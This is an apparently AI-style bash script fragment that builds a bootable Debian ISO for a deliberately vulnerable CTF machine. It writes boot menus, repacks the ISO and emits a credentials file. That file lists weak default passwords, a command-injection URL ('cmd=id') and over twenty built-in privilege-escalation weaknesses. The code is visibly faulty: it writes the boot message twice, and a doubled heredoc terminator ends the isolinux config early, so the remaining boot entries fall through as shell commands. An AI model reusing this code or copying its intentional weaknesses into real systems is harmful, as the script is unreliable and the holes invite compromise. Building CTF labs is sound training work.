echo -e "${GREEN}[+] Verifying chroot_setup.sh exists...${NC}"
if [ -f edit/preseed/chroot_setup.sh ]; then
    echo -e "${GREEN}[+] Found chroot_setup.sh, setting permissions...${NC}"
    chmod +x edit/preseed/chroot_setup.sh
    echo -e "${GREEN}[+] chroot_setup.sh is executable${NC}"
else
    echo -e "${RED}[!] chroot_setup.sh not found${NC}"
    echo -e "${RED}[!] Expected location: edit/preseed/chroot_setup.sh${NC}"
    echo -e "${RED}[!] Directory contents:$(ls -la edit/preseed/ 2>/dev/null || echo ' Directory not found')${NC}"
    exit 1
fi

# Configure isolinux with minimal boot configuration
echo -e "${GREEN}[+] Configuring minimal boot configuration...${NC}"
mkdir -p edit/isolinux
echo -e "${GREEN}[+] Applying professional CTF structure to boot menu...${NC}"

# Create professional boot message using CTF framework
cat > edit/isolinux/boot.msg << 'BOOTMSG'

 ================================================================================
                    N E X - E X P E R I E N C E   C T F
 ================================================================================

 Automated CTF Installation [DEFAULT]
 - Complete CTF setup with all challenges and privilege escalation
 - 20+ privilege escalation methods pre-configured
 - 3 original challenges integrated
 - Enhanced infrastructure and network setup

 Manual Installation
 - Standard Debian installation without CTF automation
 - Manual configuration required

 Rescue Mode
 - Boot into rescue system for troubleshooting

 Hardware Detection Mode
 - Boot with hardware detection and compatibility mode

 Expert Installation
 - Expert mode with full control over installation parameters

 Graphical Installation
 - Boot graphical installer with CTF automation (GUI mode)

 Memory Test (memtest86+)
 - Run memory diagnostics

 Boot from Local Disk
 - Boot from existing operating system

 Help and Documentation
 - View installation help and CTF framework documentation

 Default selection will occur in 30 seconds...

 ================================================================================

BOOTMSG

# Create comprehensive boot menu display solution that forces Nex-Experience CTF menu
cat > edit/isolinux/boot.msg << 'BOOTMSG'

 ================================================================================
                    N E X - E X P E R I E N C E   C T F
 ================================================================================

 Automated CTF Installation [DEFAULT]
 - Complete CTF setup with all challenges and privilege escalation
 - 20+ privilege escalation methods pre-configured
 - 3 original challenges integrated
 - Enhanced infrastructure and network setup

 Manual Installation
 - Standard Debian installation without CTF automation
 - Manual configuration required

 Rescue Mode
 - Boot into rescue system for troubleshooting

 Hardware Detection Mode
 - Boot with hardware detection and compatibility mode

 Expert Installation
 - Expert mode with full control over installation parameters

 Graphical Installation
 - Boot graphical installer with CTF automation (GUI mode)

 Memory Test (memtest86+)
 - Run memory diagnostics

 Boot from Local Disk
 - Boot from existing operating system

 Help and Documentation
 - View installation help and CTF framework documentation

 Default selection will occur in 30 seconds...

 ================================================================================

BOOTMSG

# Create final comprehensive boot menu solution with complete Debian override
cat > edit/isolinux/isolinux.cfg << 'ISOLINUX'
DEFAULT ctf_auto
PROMPT 1
TIMEOUT 30
DISPLAY boot.msg
LABEL ctf_auto
    kernel /install.amd/vmlinuz
    append vga=788 initrd=/install.amd/initrd.gz auto=true priority=critical file=/cdrom/preseed/preseed.cfg preseed/file=/cdrom/preseed/preseed.cfg preseed/file/checksum=false -- quiet
ISOLINUX
ISOLINUX
LABEL manual
    append vga=788 initrd=/install.amd/initrd.gz -- 
LABEL rescue
    kernel /install.amd/vmlinuz
    append vga=788 initrd=/install.amd/initrd.gz rescue/enable=true -- 
LABEL hardware
    kernel /install.amd/vmlinuz
    append vga=788 initrd=/install.amd/initrd.gz hw-detect/start_pcmcia=false -- 
LABEL expert
    kernel /install.amd/vmlinuz
    append vga=788 initrd=/install.amd/initrd.gz priority=low -- 
LABEL graphical
    kernel /install/gtk/vmlinuz
    append video=vesa:ywrap,mtrr vga=788 initrd=/install/gtk/initrd.gz auto=true priority=critical file=/cdrom/preseed/preseed.cfg preseed/file=/cdrom/preseed/preseed.cfg preseed/file/checksum=false -- 
LABEL memtest
    kernel /install.amd/memtest86+.bin
LABEL localboot
    localboot 0x80
LABEL help
    kernel /install.amd/vmlinuz
    append vga=788 initrd=/install.amd/initrd.gz help=true -- 
ISOLINUX

# Create new ISO with enhanced boot support
echo -e "${GREEN}[+] Creating perfect ISO with enhanced boot support...${NC}"
# Return to work directory for MBR extraction
cd "$WORK_DIR"
# Verify required files exist before ISO creation
if [ ! -f "isohdpfx.bin" ]; then
    echo -e "${RED}[!] MBR template missing, extracting...${NC}"
    
    # Check if ISO file exists and is readable
    if [ ! -f "$WORK_DIR/$ISO_VERSION" ]; then
        echo -e "${RED}[!] ISO file not found: $WORK_DIR/$ISO_VERSION${NC}"
        echo -e "${YELLOW}[!] Current directory: $(pwd)${NC}"
        echo -e "${YELLOW}[!] Looking for: $WORK_DIR/$ISO_VERSION${NC}"
        exit 1
    fi
    
    # Extract MBR template with timeout and error handling
    timeout 30 dd if="$WORK_DIR/$ISO_VERSION" bs=1 count=432 of=isohdpfx.bin 2>/dev/null || {
        echo -e "${RED}[!] Failed to extract MBR template${NC}"
        echo -e "${YELLOW}[!] Creating minimal MBR template...${NC}"
        # Create a basic MBR template if extraction fails
        printf '\0' > isohdpfx.bin
        dd if=/dev/zero bs=440 count=1 conv=notrunc >> isohdpfx.bin 2>/dev/null || true
    }
    
    # Verify MBR template was created
    if [ -f "isohdpfx.bin" ] && [ -s "isohdpfx.bin" ]; then
        echo -e "${GREEN}[+] MBR template created successfully${NC}"
    else
        echo -e "${RED}[!] Failed to create MBR template${NC}"
        exit 1
    fi
fi

# Ensure isolinux boot files exist (extract from original ISO if missing)
echo -e "${GREEN}[+] Verifying isolinux boot files...${NC}"
if [ ! -f "edit/isolinux/isolinux.bin" ]; then
    echo -e "${YELLOW}[!] Boot loader missing, attempting to extract from original ISO...${NC}"
    xorriso -osirrox on -indev "$WORK_DIR/$ISO_VERSION" -outdev edit -extract /isolinux/isolinux.bin edit/isolinux/isolinux.bin 2>/dev/null || {
        echo -e "${RED}[!] Failed to extract isolinux.bin from original ISO${NC}"
        exit 1
    }
    xorriso -osirrox on -indev "$WORK_DIR/$ISO_VERSION" -outdev edit -extract /isolinux/isolinux.bin edit/isolinux/isolinux.bin 2>/dev/null || {
        echo -e "${RED}[!] Failed to extract isolinux.bin${NC}"
        exit 1
    }
fi

# Extract boot.cat (boot catalog)
if [ ! -f "edit/isolinux/boot.cat" ]; then
    echo -e "${YELLOW}[!] boot.cat missing, will be created during ISO generation${NC}"
fi

# Extract splash.png if available (boot menu background)
if [ ! -f "edit/isolinux/splash.png" ]; then
    echo -e "${YELLOW}[!] splash.png missing, attempting to extract from original ISO...${NC}"
    xorriso -osirrox on -indev "$WORK_DIR/$ISO_VERSION" -outdev edit -extract /isolinux/splash.png edit/isolinux/splash.png 2>/dev/null || {
        echo -e "${YELLOW}[!] splash.png not found, boot menu will be plain${NC}"
    }
fi

# Verify critical boot kernel and initrd files exist
echo -e "${GREEN}[+] Verifying critical boot files...${NC}"
if [ ! -f "edit/install.amd/vmlinuz" ]; then
    echo -e "${RED}[!] Critical boot file missing: install.amd/vmlinuz${NC}"
    exit 1
fi
if [ ! -f "edit/install.amd/initrd.gz" ]; then
    echo -e "${RED}[!] Critical boot file missing: install.amd/initrd.gz${NC}"
    exit 1
fi
if [ ! -f "edit/install/gtk/vmlinuz" ]; then
    echo -e "${YELLOW}[!] Graphical installer kernel missing, GUI boot may not work${NC}"
fi
if [ ! -f "edit/install/gtk/initrd.gz" ]; then
    echo -e "${YELLOW}[!] Graphical installer initrd missing, GUI boot may not work${NC}"
fi
echo -e "${GREEN}[+] Critical boot files verified${NC}"

xorriso -as mkisofs -o ../output/Nex-Experience-CTF.iso \
    -isohybrid-mbr isohdpfx.bin \
    -c isolinux/boot.cat \
    -b isolinux/isolinux.bin \
    -no-emul-boot -boot-load-size 4 -boot-info-table \
    -V "Nex-Experience-CTF" edit || {
    echo -e "${RED}[!] ISO creation failed${NC}"
    exit 1
}

# Clean up old ISOs and verify new ISO was created
echo -e "${YELLOW}[+] Cleaning up old ISO files...${NC}"
find ../output -name "*.iso" -type f ! -name "Nex-Experience-CTF.iso" -delete 2>/dev/null || find ../output -name "*.iso" -type f ! -name "Nex-Experience-CTF.iso" -exec rm {} + 2>/dev/null || true

# Verify ISO was created
if [ ! -f "../output/Nex-Experience-CTF.iso" ]; then
    echo -e "${RED}[!] ISO file not created${NC}"
    exit 1
fi

# Verify only one ISO exists
ISO_COUNT=$(find ../output -name "*.iso" -type f | wc -l)
if [ "$ISO_COUNT" -ne 1 ]; then
    echo -e "${RED}[!] Multiple ISOs found in output directory${NC}"
    echo -e "${RED}[!] Expected 1, found $ISO_COUNT${NC}"
    exit 1
fi

echo -e "${GREEN}[+] ISO created successfully: $(ls -lh ../output/Nex-Experience-CTF.iso | awk '{print $5}')${NC}"
echo -e "${GREEN}[+] Output directory contains 1 ISO file${NC}"

echo -e "${GREEN}================================================================================${NC}"
echo -e "${GREEN}                    BUILD COMPLETED${NC}"
echo -e "${GREEN}================================================================================${NC}"
echo -e "${GREEN}ISO Location: ../output/Nex-Experience-CTF.iso${NC}"
echo -e "${GREEN}================================================================================${NC}"

# Create credentials file
cat > ../output/credentials.md << 'CREDENTIALS'
# Nex-Experience CTF - VM Credentials

## Login Information
- **Main User**: nexus
- **Password**: nexuspass123

- **Maintenance User**: maintenance  
- **Password**: maint123

## Flag Locations
- **User Flag**: /home/nexus/nexus_flag.txt
- **Root Flag**: /root/root.txt

## Challenge Access
- **Web SQLi Portal**: http://<VM_IP>/portal/
- **Steganography**: http://<VM_IP>/stego/
- **Web Injection**: http://<VM_IP>/injection.php?cmd=id

## Privilege Escalation Methods
The VM contains 20+ privilege escalation methods including:
- SUID binaries
- Sudo misconfigurations  
- Cron jobs
- Writable files
- Path manipulation
- Web injection
- NFS exports
- And many more...

## Network Information
- SSH access available on port 22
- Web services on port 80
- Additional services configured for challenges

---
*Generated by Nex-Experience CTF Build System*
CREDENTIALS
